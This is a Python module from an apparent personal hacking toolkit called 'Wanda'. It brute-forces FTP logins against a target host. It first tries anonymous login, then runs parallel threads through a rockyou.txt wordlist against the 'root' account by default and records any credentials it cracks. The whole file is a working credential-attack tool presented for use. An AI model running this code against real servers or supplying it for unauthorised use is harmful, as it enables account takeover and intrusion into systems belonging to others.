# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_ftp_brute.py — NEW FILE. FTP brute force.
import ftplib
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_ftp_brute",
    "category": "creds",
    "description": "FTP brute — parallel workers, anonymous fallback",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "21",
    "USER": "root",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "2000",
    "THREADS": "3",
    "TIMEOUT": "10",
}
REQUIRED = ["RHOST", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "hits": 0, "stop": False}


def _try_one(host, port, user, password, timeout, findings):
    if _state["stop"]:
        return False
    try:
        ftp = ftplib.FTP()
        ftp.connect(host, int(port), timeout=timeout)
        ftp.login(user, password)
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            _state["hits"] += 1
            if findings:
                findings.add_cred(user, password, host, service="ftp")
            _state["stop"] = True
        try:
            ftp.quit()
        except Exception:
            pass
        return True
    except ftplib.error_perm:
        return False
    except Exception:
        return False


def _worker(host, port, user, q, delay, timeout, max_attempts, findings):
    while not _state["stop"]:
        try:
            pw = q.get(timeout=2)
        except Exception:
            return
        if pw is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                _state["stop"] = True
                return
            _state["attempts"] += 1
        _try_one(host, port, user, pw, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    host = options["RHOST"].strip()
    port = options.get("RPORT", "21")
    user = options["USER"]
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "2000"))
    threads = max(1, min(8, int(options.get("THREADS", "3"))))
    timeout = int(options.get("TIMEOUT", "10"))

    module("FTP BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}")

    # first: anonymous check
    try:
        ftp = ftplib.FTP()
        ftp.connect(host, int(port), timeout=timeout)
        ftp.login("anonymous", "anonymous@")
        found("ANONYMOUS FTP LOGIN WORKS")
        if findings:
            findings.add_cred("anonymous", "anonymous@", host, service="ftp")
        ftp.quit()
        divider()
        success("anonymous FTP — no brute needed")
        return
    except Exception:
        info("anonymous login refused — trying brute")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "hits": 0, "stop": False})
    q = _q.Queue()
    for p in pwds:
        q.put(p)

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_worker,
                             args=(host, port, user, q, delay, timeout, max_attempts, findings),
                             daemon=True)
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["hits"]:
        success(f"FTP brute — {_state['hits']} credential(s) in {_state['attempts']} attempts ({elapsed:.1f}s)")
    else:
        info(f"FTP brute — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
